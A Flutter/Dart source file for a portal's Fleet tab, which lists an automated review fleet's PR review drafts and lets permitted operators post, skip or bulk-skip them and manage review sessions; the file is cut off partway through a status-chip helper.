import 'package:fixnum/fixnum.dart';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart'
    show FilteringTextInputFormatter, TextInputFormatter;
import 'package:flutter_markdown/flutter_markdown.dart';
import 'package:grpc/grpc.dart' show GrpcError;

import '../auth/capabilities.dart';
import '../clients.dart';
import '../gen/agent/v1/forge_registry.pb.dart';
import '../gen/agent/v1/review_fleet.pb.dart';
import '../post_choice.dart';
import '../review_times.dart';
import '../theme/seddon_colors.dart';
import 'fleet_session_dialog.dart';

/// The **Fleet** tab: view, trigger, and act on the review-fleet's PR review
/// drafts (review-fleet C14), plus light roster control. Talks to the full
/// `--serve-fleet` process (`:50086`) — the only one that wires the orchestrator
/// (`ReviewNow`), the approver (`Approve`), and the persisted history the review
/// RPCs read (`ListReviews`/`GetReview`).
///
/// Two panes: a left master list of review drafts — the **Inbox** of drafts
/// awaiting a decision, or the read-only **History** of finished ones —
/// filterable by repo/status,
/// with a collapsible **Sessions** strip above it (create/edit/delete,
/// enable/disable, "Review now"); and a right detail pane that renders the selected draft's markdown
/// body and offers **Post review** (the only outward-facing action, gated
/// behind a confirm dialog). Editing the body is increment 4.
///
/// Controls follow the signed-in user's permissions ([CapabilityScope],
/// security-hardening S13b): Approve needs `approve:review`, editing a draft
/// `write:review`, Review now `trigger:fleet`, creating/editing/enabling a
/// session `write:fleet`, deleting one `delete:fleet`.
///
/// A session reaches its forge through a **forge card** (`forge_id`, forge-auth
/// F5d2) — typically one the Forges tab made for a GitHub App install. The cards
/// are listed from the gateway's `ForgeRegistryService`, best-effort: without
/// them the strip still works, but a new session can't be created.
/// Hidden controls are a courtesy; the agent refuses the call regardless.
class FleetPage extends StatefulWidget {
  final PortalClients clients;

  /// The signed-in tenant, which owns the sessions this tab creates (a row's
  /// `user`); null when sign-in is off.
  final String? Function()? tenant;
  const FleetPage({super.key, required this.clients, this.tenant});

  @override
  State<FleetPage> createState() => _FleetPageState();
}

/// Which drafts the list shows. The **Inbox** (the default) holds the drafts
/// that still need a decision: `drafted`, and `approved` (an approval whose
/// post failed). **History** holds the finished ones — `posted`, `skipped`,
/// `superseded` — read-only.
enum _View { inbox, history }

extension on _View {
  String get label => switch (this) {
        _View.inbox => 'Inbox',
        _View.history => 'History',
      };

  /// The wire `exclude_status`: everything the other view holds. The two
  /// lists are not complements, so a status outside the five known ones would
  /// pass both; [keeps] files such a row under Inbox only.
  List<String> get exclude => switch (this) {
        _View.inbox => const ['posted', 'superseded', 'skipped'],
        _View.history => const ['drafted', 'approved'],
      };

  /// The statuses the status menu offers ('' = all of this view's).
  List<String> get statuses => switch (this) {
        _View.inbox => const ['', 'drafted', 'approved'],
        _View.history => const ['', 'posted', 'skipped', 'superseded'],
      };

  /// Whether a listed row belongs here. History is an allow-list of the
  /// finished statuses; anything else (a status this page doesn't know yet)
  /// stays in Inbox, where someone can act on it.
  bool keeps(String status) => switch (this) {
        _View.inbox => true,
        _View.history => const ['posted', 'skipped', 'superseded'].contains(status),
      };

  String get allLabel => switch (this) {
        _View.inbox => 'all open',
        _View.history => 'all finished',
      };
}

/// The most ids one SkipReviews call takes (`agent_core::MAX_SKIP_BATCH`).
const _skipBatch = 500;

/// The server's row cap on a listing (`MAX_DRAFT_ROWS`); a list this long may
/// have been cut short.
const _listCap = 500;

/// A bulk skip's outcome counts as one line, e.g. "12 skipped, 1 already
/// posted". An unknown status is shown as the server sent it.
String _skipSummary(Map<String, int> counts) {
  const order = ['skipped', 'already_skipped', 'already_posted', 'not_found'];
  final keys = [
    ...order.where(counts.containsKey),
    ...(counts.keys.where((k) => !order.contains(k)).toList()..sort()),
  ];
  if (keys.isEmpty) return 'Nothing skipped.';
  return keys.map((k) => '${counts[k]} ${k.replaceAll('_', ' ')}').join(', ');
}

/// A roster repo key (`owner__name`) as people write it.
String _repoLabel(String key) => key.replaceFirst('__', '/');

class _FleetPageState extends State<FleetPage> {
  // The repo filter: a roster repo key, or '' for every repo.
  String _repo = '';
  // Every repo seen in the roster or a listing, so the dropdown keeps its
  // choices while one repo is selected.
  final Set<String> _knownRepos = {};
  _View _view = _View.inbox;
  // The status filter within the view: one of `_view.statuses`, '' for all.
  String _status = '';

  List<ReviewSummary> _reviews = [];
  /// Whether the last listing reached the server's row cap (older rows may be
  /// hidden).
  bool _capped = false;
  List<FleetSession> _sessions = [];
  // Forge cards for the session editor; null when they could not be listed.
  List<ForgeCard>? _cards;
  String? _cardsError;
  ReviewSummary? _selected;
  // The short versions a draft's detail pane last read (GetReview), by review id.
  // The list comes from the history, which an edit doesn't update until the draft
  // is posted, so Approve and the list row prefer these.
  final Map<String, ({String condensed, String oneLine})> _shortSeen = {};

  /// A draft's short versions: what was last read of it, else the list's (which
  /// has only whether there is a condensed review, not its text).
  ({bool hasCondensed, String condensed, String oneLine}) _short(
          ReviewSummary r) =>
      switch (_shortSeen[r.reviewId]) {
        final seen? => (
            hasCondensed: seen.condensed.trim().isNotEmpty,
            condensed: seen.condensed,
            oneLine: seen.oneLine,
          ),
        null => (hasCondensed: r.hasCondensed, condensed: '', oneLine: r.oneLine),
      };
  bool _loading = true;
  String? _error;
  bool _showSessions = false;
  // A Skip all is in flight: its button is disabled, so a second can't start.
  bool _skippingAll = false;
  /// Bumped by each [_reload]; a reply from an older one is dropped.
  int _reloadGen = 0;

  @override
  void initState() {
    super.initState();
    _reload();
  }

  Future<void> _reload() async {
    // Only the newest reload writes the page: a slower, older reply (say from
    // a view switched away from) must not land under the current view.
    final gen = ++_reloadGen;
    setState(() {
      _loading = true;
      _error = null;
    });
    try {
      final req = ListReviewsRequest()
        ..repo = _repo
        ..status = _status
        ..excludeStatus.addAll(_view.exclude)
        ..limit = 0; // 0 ⇒ the server's row cap
      // Roster + drafts in parallel; roster is best-effort (the strip is
      // secondary), so a roster failure doesn't blank the drafts list.
      final reviewsF = widget.clients.fleet.listReviews(req);
      final sessionsF = widget.clients.fleet
          .list(FleetListRequest())
          .then((r) => r.sessions.toList())
          .catchError((_) => <FleetSession>[]);
      // Forge cards come from the gateway, not the fleet process; also
      // best-effort (a reviewer may not hold `read:forge_registry`).
      String? cardsError;
      final cardsF = widget.clients.forges
          .list(ForgeListRequest())
          .then<List<ForgeCard>?>((r) => r.forges.toList()..sort((a, b) => a.id.compareTo(b.id)))
          .catchError((Object e) {
        cardsError = e is GrpcError ? (e.message ?? e.codeName) : 'unreachable';
        return null;
      });
      final view = _view;
      final listed = (await reviewsF).reviews;
      final reviews = listed.where((r) => view.keeps(r.status)).toList();
      final sessions = await sessionsF;
      final cards = await cardsF;
      if (!mounted || gen != _reloadGen) return;
      setState(() {
        _reviews = reviews;
        // Keep only what was read of drafts still listed.
        final listed = {for (final r in reviews) r.reviewId};
        _shortSeen.removeWhere((id, _) => !listed.contains(id));
        // The cap is on what the server sent, before [keeps] filtered it.
        _capped = listed.length >= _listCap;
        _sessions = sessions;
        _knownRepos
          ..addAll(sessions.map((s) => s.repo))
          ..addAll(reviews.map((r) => r.repo))
          ..removeWhere((r) => r.isEmpty);
        _cards = cards;
        _cardsError = cardsError;
        // Re-select by id so an action keeps the detail pane in place.
        final selId = _selected?.reviewId;
        _selected = selId == null
            ? null
            : _reviews.where((r) => r.reviewId == selId).firstOrNull;
        _loading = false;
      });
    } catch (e) {
      if (!mounted || gen != _reloadGen) return;
      setState(() {
        _error = '$e';
        _loading = false;
      });
    }
  }

  void _snack(String msg) {
    if (!mounted) return;
    ScaffoldMessenger.of(context).showSnackBar(SnackBar(content: Text(msg)));
  }

  /// A failure the operator has to act on: the message says what to fix, so it
  /// stays long enough to read and has a Dismiss.
  void _snackFailure(String msg) {
    if (!mounted) return;
    final messenger = ScaffoldMessenger.of(context);
    messenger.showSnackBar(SnackBar(
      content: Text(msg),
      duration: const Duration(seconds: 30),
      action: SnackBarAction(
        label: 'Dismiss',
        onPressed: messenger.hideCurrentSnackBar,
      ),
    ));
  }

  Future<void> _toggleEnable(FleetSession s, bool enabled) async {
    try {
      await widget.clients.fleet.setEnabled(
        FleetSetEnabledRequest()
          ..id = s.id
          ..enabled = enabled,
      );
      _snack('${s.id} ${enabled ? "enabled" : "disabled"}.');
      await _reload();
    } catch (e) {
      _snack('Enable failed: $e');
    }
  }

  /// Create (no [base]) or edit a session, then `Put` it.
  Future<void> _editSession([FleetSession? base]) async {
    final row = await showDialog<FleetSession>(
      context: context,
      builder: (ctx) => FleetSessionDialog(
        base: base,
        cards: _cards,
        cardsError: _cardsError,
        takenIds: {for (final s in _sessions) s.id},
        tenant: widget.tenant?.call(),
      ),
    );
    if (row == null) return;
    try {
      final saved = await widget.clients.fleet.put(row);
      _snack('Session ${saved.id.isEmpty ? row.id : saved.id} saved.');
      await _reload();
    } on GrpcError catch (e) {
      _snack('Save failed: ${e.message ?? e.codeName}');
    }
  }

  Future<void> _deleteSession(FleetSession s) async {
    final ok = await showDialog<bool>(
      context: context,
      builder: (ctx) => AlertDialog(
        title: Text('Delete session "${s.id}"?'),
        content: const Text('The fleet stops reviewing this repository. Its '
            'review drafts stay listed.'),
        actions: [
          TextButton(
            key: const Key('fleet.session.delete.cancel'),
            onPressed: () => Navigator.pop(ctx, false),
            child: const Text('Cancel'),
          ),
          FilledButton(
            key: const Key('fleet.session.delete.confirm'),
            onPressed: () => Navigator.pop(ctx, true),
            child: const Text('Delete'),
          ),
        ],
      ),
    );
    if (ok != true) return;
    try {
      final reply =
          await widget.clients.fleet.delete(FleetSessionRef()..id = s.id);
      _snack(reply.deleted ? '${s.id} deleted.' : '${s.id} was already gone.');
      await _reload();
    } on GrpcError catch (e) {
      _snack('Delete failed: ${e.message ?? e.codeName}');
    }
  }

  Future<void> _reviewNow(FleetSession s) async {
    final controller = TextEditingController();
    // Review again even when this head already has a draft (that draft, if still
    // `drafted`, is superseded). Off by default: a plain queue of an unchanged PR is a
    // no-op on the server.
    var force = false;
    final prText = await showDialog<String>(
      context: context,
      builder: (ctx) => StatefulBuilder(
        builder: (ctx, setDialogState) => AlertDialog(
          title: Text('Review now — ${s.id}'),
          content: Column(
            mainAxisSize: MainAxisSize.min,
            crossAxisAlignment: CrossAxisAlignment.start,
            children: [
              TextField(
                key: const Key('fleet.reviewNow.prNumber'),
                controller: controller,
                autofocus: true,
                keyboardType: TextInputType.number,
                decoration: const InputDecoration(
                  labelText: 'PR number',
                  helperText: 'Queue a review of this PR now',
                  border: OutlineInputBorder(),
                ),
                onSubmitted: (v) => Navigator.pop(ctx, v),
              ),
              CheckboxListTile(
                key: const Key('fleet.reviewNow.force'),
                value: force,
                onChanged: (v) => setDialogState(() => force = v ?? false),
                contentPadding: EdgeInsets.zero,
                controlAffinity: ListTileControlAffinity.leading,
                title: const Text('Review again'),
                subtitle: const Text(
                    'Even if this head already has a draft (it is superseded)'),
              ),
            ],
          ),
          actions: [
            TextButton(
              key: const Key('fleet.reviewNow.cancel'),
              onPressed: () => Navigator.pop(ctx),
              child: const Text('Cancel'),
            ),
            FilledButton(
              key: const Key('fleet.reviewNow.queue'),
              onPressed: () => Navigator.pop(ctx, controller.text),
              child: const Text('Queue'),
            ),
          ],
        ),
      ),
    );
    controller.dispose();
    final pr = int.tryParse((prText ?? '').trim());
    if (pr == null || pr <= 0) return;
    try {
      final reply = await widget.clients.fleet.reviewNow(
        ReviewNowRequest()
          ..sessionId = s.id
          ..prNumber = Int64(pr)
          ..force = force,
      );
      _snack(reply.accepted
          ? 'Queued ${force ? 'a fresh review' : 'review'} of PR #$pr on ${s.id}.'
          : 'PR #$pr already pending/in-flight — coalesced.');
      await _reload();
    } catch (e) {
      _snack('Review now failed: $e');
    }
  }

  /// Ask the server to rebuild the row's repo index now (review-graph 5a-ii).
  Future<void> _reindex(FleetSession s) async {
    try {
      final reply =
          await widget.clients.fleet.reindex(FleetReindexRequest()..id = s.id);
      _snack(switch (reply.outcome) {
        'queued' => 'Re-index of ${s.id} queued.',
        'coalesced' => '${s.id} was already queued; that job now rebuilds.',
        'too_soon' => '${s.id} was re-indexed recently; try again in '
            '${reply.retryAfterSecs} s.',
        'busy' => 'The index queue is full; ${s.id} was not queued. '
            'Try again shortly.',
        // A newer server's outcome, shown as text and cut short.
        _ => 'Re-index of ${s.id}: ${_clip(reply.outcome, 40)}.',
      });
      await _reload();
    } on GrpcError catch (e) {
      _snack('Re-index failed: ${e.message ?? e.codeName}');
    }
  }

  /// [s] cut to [max] characters (runes, so a surrogate pair is never split).
  static String _clip(String s, int max) => s.runes.length > max
      ? '${String.fromCharCodes(s.runes.take(max))}…'
      : s;

  /// A roster row's subtitle: its repo and forge card, led by the index state
  /// when the theme names states (`status_icons`), so the name is never cut off.
  String _sessionSubtitle(FleetSession s) {
    final repo = s.forgeId.isEmpty ? s.repo : '${s.repo} · ${s.forgeId}';
    return SeddonColors.of(context).statusIcons && s.hasIndex()
        ? 'index ${s.index.state} · $repo'
        : repo;
  }

  /// The row's repo index status as a distinct icon shape (never colour
  /// alone, visual/08-accessibility.md), with the details in its tooltip. With
  /// [onReindex] the badge is also the Re-index button, so the narrow roster
  /// row keeps room for the session id.
  Widget _indexChip(FleetSession s, {VoidCallback? onReindex}) {
    final c = SeddonColors.of(context);
    final ix = s.index;
    final (icon, color) = switch (ix.state) {
      'ready' => (Icons.manage_search, c.success),
      'stale' => (Icons.update, c.warning),
      'failed' => (Icons.error_outline, Theme.of(context).colorScheme.error),
      _ => (Icons.hourglass_empty, c.info), // pending, indexing
    };
    final base = ix.baseSha.length >= 12 ? ix.baseSha.substring(0, 12) : '';
    final detail = [
      'Index: ${ix.state}',
      if (base.isNotEmpty) 'base $base',
      if (base.isNotEmpty) '${ix.files} files${ix.partial ? " (partial)" : ""}',
      if (ix.error.isNotEmpty) ix.error,
    ].join(' · ');
    final glyph = Icon(icon,
        key: Key('fleet.session.index.${s.id}'),
        size: 18,
        color: color,
        semanticLabel: 'index ${ix.state}');
    // Glyph only: the roster row is narrow, so a theme that names states
    // (`status_icons`) gets the name in the subtitle instead (`_sessionSubtitle`).
    // The same padding either way, so every row's title starts at one place.
    if (onReindex == null) {
      return Tooltip(
          message: detail,
          child: Padding(padding: const EdgeInsets.all(6), child: glyph));
    }
    return Tooltip(
      message: '$detail\nClick to re-index',
      child: Semantics(
        button: true,
        label: 'Re-index ${s.id}',
        child: InkWell(
          key: Key('fleet.session.reindex.${s.id}'),
          onTap: onReindex,
          customBorder: const CircleBorder(),
          child: Padding(padding: const EdgeInsets.all(6), child: glyph),
        ),
      ),
    );
  }

  Future<void> _approve(ReviewSummary r) async {
    // What to post: the row's choice, when the draft has that version.
    // A draft names its repo, not its roster row; with two rows on one repo the
    // first listed sets the default (the operator can still pick).
    final rowPost =
        _sessions.where((s) => s.repo == r.repo).firstOrNull?.post ?? '';
    // Read the draft now: the list's short versions can be stale (another operator
    // may have edited them), and the dialog shows what will be posted.
    try {
      final fresh = await widget.clients.fleet
          .getReview(GetReviewRequest()..reviewId = r.reviewId);
      _shortSeen[r.reviewId] =
          (condensed: fresh.condensedBody, oneLine: fresh.meta.oneLine);
    } catch (_) {
      // Fall back to what is known; the agent falls back too.
    }
    if (!mounted) return;
    final short = _short(r);
    var choice = initialPostChoice(rowPost,
        hasCondensed: short.hasCondensed, oneLine: short.oneLine);
    final ok = await showDialog<bool>(
      context: context,
      builder: (ctx) => StatefulBuilder(
        builder: (ctx, setDialog) => AlertDialog(
          title: Text('Post review to PR #${r.prNumber}?'),
          content: SizedBox(
            width: 420,
            child: Column(
              mainAxisSize: MainAxisSize.min,
              crossAxisAlignment: CrossAxisAlignment.start,
              children: [
                const Text(
                  'This posts the draft to the forge as a comment-only review. '
                  'It does not approve the PR or request changes. It is '
                  'outward-facing and cannot be taken back.',
                ),
                const SizedBox(height: 12),
                Text('What to post', style: Theme.of(ctx).textTheme.titleSmall),
                RadioGroup<PostChoice>(
                  groupValue: choice,
                  onChanged: (v) => setDialog(() => choice = v ?? choice),
                  child: Column(
                    mainAxisSize: MainAxisSize.min,
                    children: [
                      for (final c in PostChoice.values)
                        if (postChoiceAvailable(c,
                                hasCondensed: short.hasCondensed,
                                oneLine: short.oneLine)
                            case final available)
                          RadioListTile<PostChoice>(
                            key: Key('fleet.approve.post.${c.wire}'),
                            contentPadding: EdgeInsets.zero,
                            dense: true,
                            title: Text(c.label),
                            value: c,
                            // The agent would fall back, so don't offer a version
                            // the draft hasn't got.
                            enabled: available,
                            subtitle:
                                available ? null : const Text('This draft has none'),
                          ),
                    ],
                  ),
                ),
                const SizedBox(height: 8),
                // What will be posted, so the choice isn't made blind.
                Container(
                  key: const Key('fleet.approve.preview'),
                  width: double.infinity,
                  constraints: const BoxConstraints(maxHeight: 140),
                  padding: const EdgeInsets.all(8),
                  decoration: BoxDecoration(
                    border: Border.all(color: Theme.of(ctx).dividerColor),
                  ),
                  child: SingleChildScrollView(
                    child: Text(
                      switch (choice) {
                        PostChoice.full => 'The full review, as shown under Full.',
                        PostChoice.oneLine => short.oneLine,
                        PostChoice.condensed => short.condensed.isEmpty
                            ? 'The concise version.'
                            : short.condensed,
                        PostChoice.both => short.condensed.isEmpty
                            ? 'The concise version, then the full review collapsed.'
                            : '${short.condensed}\n(then the full review, collapsed)',
                      },
                      style: Theme.of(ctx).textTheme.bodySmall,
                    ),
                  ),
                ),
              ],
            ),
          ),
          actions: [
            TextButton(
              key: const Key('fleet.approve.cancel'),
              onPressed: () => Navigator.pop(ctx, false),
              child: const Text('Cancel'),
            ),
            FilledButton(
              key: const Key('fleet.approve.confirm'),
              onPressed: () => Navigator.pop(ctx, true),
              child: const Text('Post review'),
            ),
          ],
        ),
      ),
    );
    if (ok != true) return;
    try {
      final reply = await widget.clients.fleet.approve(
        ApproveRequest()
          ..reviewId = r.reviewId
          ..post = choice.wire,
      );
      switch (reply.status) {
        case 'posted':
          _snack('Posted${reply.detail.isEmpty ? "" : ": ${reply.detail}"}');
        case 'already_posted':
          _snack('Already posted.');
        case 'not_found':
          _snack('Draft not found (superseded?).');
        case 'skipped':
          _snack('This draft was skipped; nothing posted.');
        default:
          _snack('Post: ${reply.status}');
      }
      await _reload();
    } on GrpcError catch (e) {
      // The server says why (e.g. the forge credential can't write reviews).
      _snackFailure('Post failed: ${e.message ?? e.codeName}');
    } catch (e) {
      _snackFailure('Post failed: $e');
    }
  }

  /// Skip a draft: it is never posted and moves to History.
  Future<void> _skip(ReviewSummary r) async {
    final ok = await showDialog<bool>(
      context: context,
      builder: (ctx) => AlertDialog(
        title: Text('Skip review of PR #${r.prNumber}?'),
        content: const Text(
          'The draft is never posted, and moves to History. A new commit on '
          'the PR gets a fresh review.',
        ),
        actions: [
          TextButton(
            key: const Key('fleet.skip.cancel'),
            onPressed: () => Navigator.pop(ctx, false),
            child: const Text('Cancel'),
          ),
          FilledButton(
            key: const Key('fleet.skip.confirm'),
            onPressed: () => Navigator.pop(ctx, true),
            child: const Text('Skip'),
          ),
        ],
      ),
    );
    if (ok != true) return;
    try {
      final reply = await widget.clients.fleet.skipReview(
        SkipReviewRequest()..reviewId = r.reviewId,
      );
      switch (reply.status) {
        case 'skipped':
          _snack('Skipped PR #${r.prNumber}.');
        case 'already_skipped':
          _snack('Already skipped.');
        case 'already_posted':
          _snack('Already posted; nothing to skip.');
        case 'not_found':
          _snack('Draft not found.');
        default:
          _snack('Skip: ${reply.status}');
      }
      await _reload();
    } catch (e) {
      _snack('Skip failed: $e');
    }
  }

  /// Skip every draft the Inbox shows. The ids are the ones on screen when the
  /// button is pressed — a draft that arrives later is never skipped by it.
  Future<void> _skipAll() async {
    final ids = [for (final r in _reviews) r.reviewId];
    if (ids.isEmpty) return;
    final where = _repo.isEmpty ? 'across all repos' : 'in ${_repoLabel(_repo)}';
    // A full listing may have older drafts behind it, which this can't reach.
    final capped = _capped;
    final ok = await showDialog<bool>(
      context: context,
      builder: (ctx) => AlertDialog(
        title: Text('Skip all ${ids.length} shown drafts?'),
        content: Text(
          'The ${ids.length} drafts listed $where are never posted. They move '
          'to History. A new commit on a PR gets a fresh review.'
          '${capped ? '\n\nThe list stops at $_listCap, so older drafts may be '
              'hidden. Any that are stay in the Inbox; press Skip all again '
              'for them.' : ''}',
          key: const Key('fleet.skipAll.body'),
        ),
        actions: [
          TextButton(
            key: const Key('fleet.skipAll.cancel'),
            onPressed: () => Navigator.pop(ctx, false),
            child: const Text('Cancel'),
          ),
          FilledButton(
            key: const Key('fleet.skipAll.confirm'),
            onPressed: () => Navigator.pop(ctx, true),
            child: const Text('Skip all'),
          ),
        ],
      ),
    );
    if (ok != true || _skippingAll) return;
    setState(() => _skippingAll = true);
    final counts = <String, int>{};
    try {
      // Today this runs once: a listing is at most `MAX_DRAFT_ROWS`, which
      // agent-core asserts is <= `MAX_SKIP_BATCH`. It batches anyway, so the
      // page stays correct if the two caps ever diverge.
      for (var i = 0; i < ids.length; i += _skipBatch) {
        final reply = await widget.clients.fleet.skipReviews(
          SkipReviewsRequest()
            ..reviewIds.addAll(ids.skip(i).take(_skipBatch)),
        );
        for (final r in reply.results) {
          counts[r.status] = (counts[r.status] ?? 0) + 1;
        }
      }
      _snack(_skipSummary(counts));
    } catch (e) {
      _snack('Skip all failed: $e'
          '${counts.isEmpty ? "" : " (after ${_skipSummary(counts)})"}');
    } finally {
      if (mounted) setState(() => _skippingAll = false);
    }
    if (!mounted) return;
    await _reload();
  }

  @override
  Widget build(BuildContext context) {
    final theme = Theme.of(context);
    return Column(
      crossAxisAlignment: CrossAxisAlignment.stretch,
      children: [
        // Filter bar.
        Material(
          color: theme.colorScheme.surfaceContainerHighest,
          child: Padding(
            padding: const EdgeInsets.symmetric(horizontal: 16, vertical: 8),
            // A Wrap, not a Row: on a narrow window the filters move to a
            // second line instead of clipping off the edge.
            child: Wrap(
              spacing: 12,
              runSpacing: 4,
              crossAxisAlignment: WrapCrossAlignment.center,
              children: [
                const Row(
                  mainAxisSize: MainAxisSize.min,
                  children: [
                    Icon(Icons.rate_review_outlined, size: 18),
                    SizedBox(width: 8),
                    Text('Review drafts',
                        style: TextStyle(fontWeight: FontWeight.bold)),
                  ],
                ),
                // Fixed width: a long owner/name ellipsizes rather than
                // widening the bar.
                SizedBox(
                  width: 260,
                  child: DropdownButton<String>(
                    key: const Key('fleet.filter.repo'),
                    isExpanded: true,
                    value: _repo,
                    items: [
                      const DropdownMenuItem(
                          value: '', child: Text('all repos')),
                      for (final r in ({
                        ..._knownRepos,
                        if (_repo.isNotEmpty) _repo
                      }.toList()
                        ..sort()))
                        DropdownMenuItem(
                            value: r,
                            child: Text(_repoLabel(r),
                                overflow: TextOverflow.ellipsis)),
                    ],
                    onChanged: (v) {
                      if (v == null) return;
                      setState(() => _repo = v);
                      _reload();
                    },
                  ),
                ),
                SegmentedButton<_View>(
                  key: const Key('fleet.view'),
                  segments: [
                    for (final v in _View.values)
                      ButtonSegment(value: v, label: Text(v.label)),
                  ],
                  selected: {_view},
                  showSelectedIcon: false,
                  onSelectionChanged: (s) {
                    if (s.first == _view) return;
                    setState(() {
                      _view = s.first;
                      _status = '';
                      _selected = null;
                    });
                    _reload();
                  },
                ),
                DropdownButton<String>(
                  key: const Key('fleet.filter.status'),
                  value: _status,
                  items: [
                    for (final s in _view.statuses)
                      DropdownMenuItem(
                        value: s,
                        child: Text(s.isEmpty ? _view.allLabel : s),
                      ),
                  ],
                  onChanged: (v) {
                    if (v == null) return;
                    setState(() => _status = v);
                    _reload();
                  },
                ),
                OutlinedButton.icon(
                  key: const Key('fleet.filter.refresh'),
                  onPressed: _reload,
                  icon: const Icon(Icons.refresh, size: 18),
                  label: const Text('Refresh'),
                ),
                // Clear the Inbox in one go: skips exactly the drafts listed.
                if (_view == _View.inbox &&
                    !_loading &&
                    _error == null &&
                    _reviews.isNotEmpty &&
                    CapabilityScope.of(context).can('approve', 'review'))
                  OutlinedButton.icon(
                    key: const Key('fleet.skipAll'),
                    onPressed: _skippingAll ? null : _skipAll,
                    icon: const Icon(Icons.block, size: 18),
                    label: Text('Skip all ${_reviews.length} shown'),
                  ),
              ],
            ),
          ),
        ),
        const Divider(height: 1),
        Expanded(child: _body()),
      ],
    );
  }

  Widget _body() {
    if (_loading) return const Center(child: CircularProgressIndicator());
    if (_error != null) {
      return _OfflineRetry(
          key: const Key('fleet.error.retry'),
          message: _error!,
          onRetry: _reload);
    }
    return Row(
      crossAxisAlignment: CrossAxisAlignment.stretch,
      children: [
        SizedBox(width: 360, child: _leftColumn()),
        const VerticalDivider(width: 1),
        Expanded(
          child: _selected == null
              ? const Center(child: Text('Select a review draft'))
              : _DraftDetail(
                  key: ValueKey(_selected!.reviewId),
                  clients: widget.clients,
                  summary: _selected!,
                  readOnly: _view == _View.history,
                  onApprove: () => _approve(_selected!),
                  onSkip: () => _skip(_selected!),
                  onShortVersions: (id, condensed, oneLine) => setState(() =>
                      _shortSeen[id] = (condensed: condensed, oneLine: oneLine)),
                ),
        ),
      ],
    );
  }

  Widget _leftColumn() {
    return Column(
      children: [
        _sessionsStrip(),
        const Divider(height: 1),
        // The listing stops at the server's row cap; say so rather than let a
        // full page pass for everything.
        if (_capped)
          Padding(
            key: const Key('fleet.list.capped'),
            padding: const EdgeInsets.fromLTRB(16, 6, 16, 6),
            child: Text('Showing the newest $_listCap; older ones may be hidden.',
                style: Theme.of(context).textTheme.bodySmall),
          ),
        Expanded(
          child: _reviews.isEmpty
              ? Center(
                  child: Padding(
                    padding: const EdgeInsets.all(16),
                    child: Text(
                        _status.isNotEmpty
                            ? 'No review drafts match.'
                            : _view == _View.inbox
                                ? 'Inbox empty: no drafts await a decision.'
                                : 'No finished drafts yet.',
                        textAlign: TextAlign.center),
                  ),
                )
              : ListView.builder(
                  itemCount: _reviews.length,
                  itemBuilder: (ctx, i) {
                    final r = _reviews[i];
                    return ListTile(
                      key: Key('fleet.review.item.${r.reviewId}'),
                      selected: _selected?.reviewId == r.reviewId,
                      dense: SeddonColors.of(context).denseLists,
                      title: Text('PR #${r.prNumber} · ${r.repo}',
                          maxLines: 1, overflow: TextOverflow.ellipsis),
                      subtitle: Column(
                        crossAxisAlignment: CrossAxisAlignment.start,
                        children: [
                          Text(
                            [
                              'risk ${r.riskScore.toStringAsFixed(2)}'
                                  '${r.gateFailed ? " · gate failed" : ""}',
                              openedAgo(r, DateTime.now()),
                              '${r.nFindings} static-analysis findings',
                            ].whereType<String>().join(' · '),
                            maxLines: 1,
                            overflow: TextOverflow.ellipsis,
                          ),
                          // The one-line review, when the draft has one.
                          if (_short(r).oneLine.trim().isNotEmpty)
                            Text(
                              _short(r).oneLine,
                              key: Key('fleet.review.one_line.${r.reviewId}'),
                              maxLines: 1,
                              overflow: TextOverflow.ellipsis,
                              style: const TextStyle(fontStyle: FontStyle.italic),
                            ),
                        ],
                      ),
                      leading: _statusChip(r.status),
                      onTap: () => setState(() => _selected = r),
                    );
                  },
                ),
        ),
      ],
    );
  }

  Widget _sessionsStrip() {
    final caps = CapabilityScope.of(context);
    return ExpansionTile(
      initiallyExpanded: _showSessions,
      onExpansionChanged: (v) => setState(() => _showSessions = v),
      leading: const Icon(Icons.dns_outlined),
      title: Text('Sessions (${_sessions.length})',
          style: const TextStyle(fontWeight: FontWeight.bold)),
      childrenPadding: EdgeInsets.zero,
      children: [
        if (caps.can('write', 'fleet'))
          Align(
            alignment: Alignment.centerLeft,
            child: Padding(
              padding: const EdgeInsets.symmetric(horizontal: 8),
              child: TextButton.icon(
                key: const Key('fleet.session.new'),
                onPressed: () => _editSession(),
                icon: const Icon(Icons.add, size: 18),
                label: const Text('New session'),
              ),
            ),
          ),
        if (_sessions.isEmpty)
          ListTile(
            dense: SeddonColors.of(context).denseLists,
            title: const Text('No roster sessions.'),
          ),
        ..._sessions.map((s) => ListTile(
                    key: Key('fleet.session.item.${s.id}'),
                    dense: SeddonColors.of(context).denseLists,
                    // Only a server that indexes rows reports `index`, and a
                    // disabled row is refused, so Re-index needs both.
                    leading: s.hasIndex()
                        ? _indexChip(s,
                            onReindex: caps.can('trigger', 'fleet') && s.enabled
                                ? () => _reindex(s)
                                : null)
                        : null,
                    title: Text(s.id,
                        maxLines: 1, overflow: TextOverflow.ellipsis),
                    subtitle: Text(_sessionSubtitle(s),
                        maxLines: 1, overflow: TextOverflow.ellipsis),
                    trailing: Row(
                      mainAxisSize: MainAxisSize.min,
                      children: [
                        if (caps.can('trigger', 'fleet'))
                          IconButton(
                            key: Key('fleet.session.reviewNow.${s.id}'),
                            icon: const Icon(Icons.play_circle_outline),
                            tooltip: 'Review now',
                            visualDensity: VisualDensity.compact,
                            onPressed: () => _reviewNow(s),
                          ),
                        if (caps.can('write', 'fleet'))
                          IconButton(
                            key: Key('fleet.session.edit.${s.id}'),
                            icon: const Icon(Icons.edit_outlined),
                            tooltip: 'Edit',
                            visualDensity: VisualDensity.compact,
                            onPressed: () => _editSession(s),
                          ),
                        if (caps.can('delete', 'fleet'))
                          IconButton(
                            key: Key('fleet.session.delete.${s.id}'),
                            icon: const Icon(Icons.delete_outline),
                            tooltip: 'Delete',
                            visualDensity: VisualDensity.compact,
                            onPressed: () => _deleteSession(s),
                          ),
                        Switch(
                          key: Key('fleet.session.enable.${s.id}'),
                          value: s.enabled,
                          onChanged: caps.can('write', 'fleet')
                              ? (v) => _toggleEnable(s, v)
                              : null,
                        ),
                      ],
                    ),
                  )),
      ],
    );
  }

  /// A review's status as a distinct icon shape (never colour alone,
  /// visual/08-accessibility.md), plus its name as text when the theme asks
  /// for `status_icons`.
  Widget _statusChip(String status) {
    final c = SeddonColors.of(context);
    final (icon, color) = switch (status) {
      'posted' => (Icons.upload, c.success),
      'approved' => (Icons.check_circle_outline, c.info),
      'superseded' => (Icons.remove_circle_outline, c.muted),
      'skipped' => (Icons.block, c.muted),
